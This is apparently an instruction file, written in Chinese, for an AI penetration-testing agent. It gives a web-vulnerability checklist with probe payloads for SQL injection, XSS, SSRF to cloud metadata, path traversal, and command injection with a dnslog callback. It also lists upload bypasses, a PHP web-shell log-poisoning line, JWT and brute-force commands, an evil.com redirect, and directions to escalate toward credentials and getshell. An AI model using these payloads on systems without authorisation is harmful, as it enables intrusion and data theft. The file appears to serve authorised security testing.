---
name: web-vuln-hunting
description: 对每个输入点/端点做系统化漏洞排查与确认时调用。发现参数、表单、API、重定向、文件操作、鉴权点时立即加载本 skill，按检查表逐类确认并产出带 traffic 证据的 finding。
mcps: browser
---

# Web 漏洞排查与确认

目标：**不漏洞、不跑偏、每个洞都拿到可复现证据并落进探索图**。

凡遇到任何用户可控输入（`?id=`、表单字段、JSON 字段、Header、Cookie、路径段、文件名、上传点、跳转参数），必须按本表系统过一遍，**禁止只测一两类就换目标**。

---

## 一、铁律（违反即跑偏）

1. **一个输入点，过完整张表**。依次尝试：注入类 → 包含类 → 执行类 → 逻辑类 → 客户端类。
2. **报洞前必须有可复现证据**：请求原文 + 关键响应片段（或延迟/布尔差异）。**不许"疑似"上报**；也不许一次失败就放弃——换编码、换闭合、换上下文再试。
3. **先确认再深入**：先用低噪声确认 payload（`'`、`"`、`{{7*7}}`、`;id`、`../../etc/passwd`）确认存在，确认后再构造利用链。
4. **禁止跳跃式利用**：没确认 SQLi 就 `sqlmap --dbs` 全量 dump = 跑偏。顺序永远是 **枚举 → 判定 → 确认 → 利用 → 扩大**。
5. **失败 2 次换策略，不重复同一命令**：换工具、换 payload 变体、换注入位置（参数 / Header / Cookie / JSON 层级）。
6. **每个输入点都记结论**，哪怕"无洞"也记进探索图（避免重复劳动、避免漏测）。

---

## 二、按类别的检查表（每个输入点逐条过）

### 1. SQL 注入（最高优先）

- **报错探测**：`'`、`"`、`)`、`\` —— 看是否 500 / 报错 / 页面变化
- **布尔**：`AND 1=1` vs `AND 1=2`
- **时间**：`AND SLEEP(3)`（MySQL）/ `;WAITFOR DELAY '0:0:3'`（MSSQL）
- **数字型**：`?id=1 AND 1=2`；**字符型**：`?id=1' AND '1'='2'-- -`；**JSON**：`{"id":"1' "}`
- **确认后**：`sqlmap -r req.txt --level=5 --risk=3 --batch --dbs`
- **手注报错**：`and updatexml(1,concat(0x7e,database()),1)`
- **别漏的位置**：Header（`X-Forwarded-For` / `User-Agent` / `Referer`）、Cookie、二次注入、`ORDER BY` / `LIMIT` 位
- **NoSQL**：`{"$ne":null}`、`{"$gt":""}`、`' || '1'=='1`、`{"username":{"$regex":"^a"}}`

### 2. XSS

- 反射型：参数回显未转义；Stored：留言/昵称/文件名；DOM：`location.hash` / `innerHTML`
- 确认：`"><svg onload=alert(1)>`、`javascript:alert(1)`、`'"><img src=x onerror=alert(1)>`
- 工具：`dalfox url "http://t/?q=FUZZ"`
- 留意：CSP 绕过、WAF 绕过（大小写、编码、`<svg>`）

### 3. SSRF

- 触发点：`url=`、`img=`、`fetch=`、`webhook=`、`callback=`、`path=`、文件导入、PDF 生成、图片抓取
- 确认：替换为 `http://127.0.0.1:PORT`、`http://169.254.169.254/latest/meta-data/`（云元数据）、DNSLog 外带
- 绕过：`http://127.1`、`http://0.0.0.0`、`http://[::1]`、十进制 IP、`@` 混淆、302 跳转、DNS rebinding

### 4. 文件包含 / 路径穿越

- LFI：`../../../../etc/passwd`、`....//`、`..%2f`、`php://filter/convert.base64-encode/resource=index.php`
- log 投毒 getshell：UA 注入 `<?php system($_GET[0]);?>` → 包含 access.log
- 路径穿越：`/download?file=../../etc/passwd`、`/static/..%2f..%2f`

### 5. 命令注入 / 代码执行

- 确认：`;id`、`|id`、`$(id)`、`` `id` ``、`%0aid`、`&whoami`、`||ping -c1 <dnslog>`
- SSTI：`{{7*7}}`、`${7*7}`、`#{7*7}`、`<%= 7*7 %>`、`{{7*'7'}}`（Jinja2）
- 反序列化：Java `ysoserial`、PHP `phpggc`、Python pickle

### 6. 文件上传

- 后缀绕过：`.php5`、`.phtml`、`.php.jpg`、`.pHp`、`%00.php`、`;.php`、双写 `.pphphp`
- 绕过：Content-Type、magic bytes（`GIF89a` + php）、`.htaccess`、`.user.ini`、竞争上传
- **确认标准**：上传后能访问**且执行**（返回 `phpinfo` 或 `id` 输出）才算成立

### 7. 认证 / 授权

- **认证绕过**：`admin' --`、大小写、数组注入 `user[]=admin`、`==` vs `===`、JWT none/弱密钥、改 `role` / `isAdmin` 字段
- **越权 / IDOR**：改 `id` / `userId` / `orderId` 访问他人资源；垂直越权（普通用户调管理员接口）
- **默认凭据**：`admin/admin`、`admin/123456`、`test/test`
- **JWT**：`alg:none`、弱密钥爆破（`hashcat -m 16500`）、`kid` 注入、篡改 payload

### 8. 其他（快速过）

- 开放重定向：`?redirect=http://evil.com`、`//evil.com`、`\evil.com`
- CSRF：无 token / token 可预测 / 不校验 Referer
- XXE：`<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>`
- CRLF：`%0d%0a` → 响应头拆分 / 日志注入
- 请求走私：`Content-Length` vs `Transfer-Encoding` 冲突
- 信息泄露：`/.git/`、`/.svn/`、`/.env`、`/backup.zip`、`/phpinfo.php`、报错堆栈、`/swagger-ui.html`、`/actuator/env`
- 弱口令：登录 / 后台 / SSH

---

## 三、端点级排查顺序（每拿到一个新接口照此走）

1. **识类型**：读参数名与响应 → 猜功能（查询 / 登录 / 上传 / 跳转 / 管理）
2. **定注入点**：哪些字段进了后端 / 数据库 / 文件 / 命令 / 请求对象
3. **逐类确认**（第二节），每类 1–3 个低噪声 payload
4. **命中即深挖**：确认存在的洞 → 构造利用链 → 扩大影响（读文件 → 读源码 → 找凭据 → getshell）
5. **未命中就记结论**，换下一个参数 / 端点

---

## 四、工具映射（本机已装，`command -v` 可直接验证）

| 场景 | 命令 |
|---|---|
| 目录/文件爆破 | `ffuf -w /opt/wordlists/common.txt -u http://t/FUZZ` · `feroxbuster -u http://t` · `gobuster dir -u http://t -w /opt/wordlists/common.txt` |
| 参数发现 | `arjun -u http://t/api` · `ffuf` 顶参数字典 |
| 子域/资产 | `subfinder -d t.com` · `naabu -host t.com` · `httpx -l subs.txt` |
| 爬取/JS 提取 | `katana -u http://t -jc` · `gau t.com` · `waybackurls t.com` |
| 漏洞扫描 | `nuclei -u http://t -severity low,medium,high,critical`（模板在 `/root/nuclei-templates`，14104 个） |
| SQLi | `sqlmap -u "http://t/?id=1" --batch --level=5 --risk=3 --dbs` |
| XSS | `dalfox url "http://t/?q=FUZZ"` |
| 指纹/WAF | `whatweb http://t` · `wafw00f http://t` · `nmap -sV -p- t` |
| 综合扫描 | `nikto -h http://t` |
| 弱口令 | `hydra -l admin -P /opt/wordlists/Passwords-10k.txt t http-post-form "..."` |
| 凭证泄露 | `gitleaks detect -s .` · `trufflehog filesystem .` · `nuclei -t /root/nuclei-templates/exposures/` |

**代理已自动注入**：worker 执行 Bash 时环境已带 `HTTP_PROXY` / `HTTPS_PROXY` / `SSL_CERT_FILE`，多数工具无需手动加 `-x`。若某工具不读环境变量，显式加 `-proxy` 并用 `-k` 跳过 CA 校验。

---

## 五、取证与上报纪律（本 skill 的核心约束）

### 5.1 证据链必须走 traffic 库

worker 的工具调用全程经记录代理抓取，所以**证据不是自己粘贴的文本，而是可索引的流量记录**：

1. 执行探测命令
2. `traffic_search` 用 `host` + `body_contains` 定位这次请求（如 `body_contains: "SQL syntax"`）
3. `traffic_get` 逐条核实请求/响应确实支持漏洞结论
4. 把真实 ID 填进 `report_finding` 的 `traffic_refs`，并按复现顺序标 `role`：
   - `baseline` — 正常对照（无 payload 的原始请求）
   - `proof` — 漏洞证明（payload 命中）
   - `verification` — 补充验证
   - `supporting` — 辅助证据

**禁止**：猜 ID、按域名/时间推定关联、仅为凑包重复探测。非 HTTP 漏洞（TCP/协议类）或未采集时 `traffic_refs` 省略或传 `[]`，在 `evidence` 里说明原因。

### 5.2 `report_finding` 必填字段

| 字段 | 要求 |
|---|---|
| `vulnclass` | 类别标识：`sqli` / `xss` / `ssrf` / `lfi` / `rce` / `upload` / `authz` / `idor` / `jwt` / `redirect` / `csrf` / `xxe` / `crlf` / `smuggling` / `infoleak` / `weakcred` / `nosqli` / `ssti` / `deserialization` |
| `name` | 具体漏洞名，如「用户查询接口 id 参数布尔盲注」 |
| `severity` | `critical` / `high` / `medium` / `low` |
| `summary` | 一句话说清：什么位置、什么类型、影响什么 |
| `evidence` | 请求原文 + 能证明漏洞的关键响应片段（不要贴整段 dump） |
| `intent_id` | 你领到的当前意图 id |
| `asset_ids` | 受影响资产 id（从 `list_assets` 拿） |

### 5.3 否定结论也要落图

用 `record_fact` 记录"参数不可注入 / 未发现登录入口 / 端口关闭"，并标注 `confidence`：

- `observed` — 手段确已穷尽且输出里直接看到
- `inferred` — 只探一次、看起来像、证据弱

**多观察汇总成一条 fact**（`summary` 一句话概括 + `detail` 放细节），不要拆成多条把图谱撑爆。

### 5.4 硬性 must / must not

- **must**：finding 必须带能证明漏洞存在的证据（traffic 绑定或等价可验证材料）
- **must**：每个目标收尾时汇总「已测输入点清单 + 每点结论 + 命中漏洞 + 未验证项」
- **must not**：无证据上报；同一 payload 第三次重复；放弃未测完的参数；把"目录存在"当漏洞

---

## 六、完成定义

全部满足方可声称本轮 web 漏洞排查完成：

- [ ] 目标所有入口（URL 参数 / 表单 / JSON / Header / Cookie / 文件上传 / 跳转参数）已枚举并逐条过表
- [ ] 每个输入点至少覆盖：注入类、包含类、执行类、逻辑类、客户端类
- [ ] 命中的漏洞均有 `traffic_refs` 绑定或等价证据，且已 `report_finding`
- [ ] 未命中的输入点均以 `record_fact` 记入探索图（含 `confidence`）
- [ ] 每个 finding 的 `asset_ids` 已关联（没有就先 `insert_assets` 登记资产）
- [ ] 输出「已测清单 + 结论 + 命中 + 未验证项」汇总

---

## 七、完成后回写

- 新发现的端点 / 服务 → `insert_assets`（`type=endpoint` 需 `url` + `method`；`type=service` HTTP 需 `url`）
- 确认漏洞 → `report_finding`（带 `traffic_refs`）
- 否定结论 / 指纹 / 技术栈 → `record_fact`（汇总成一条，带 `evidence` + `confidence`）
- 需要人判断的岔路（要不要打内网、要不要爆破）→ `add_hint` 交回规划者，不要自行扩大范围
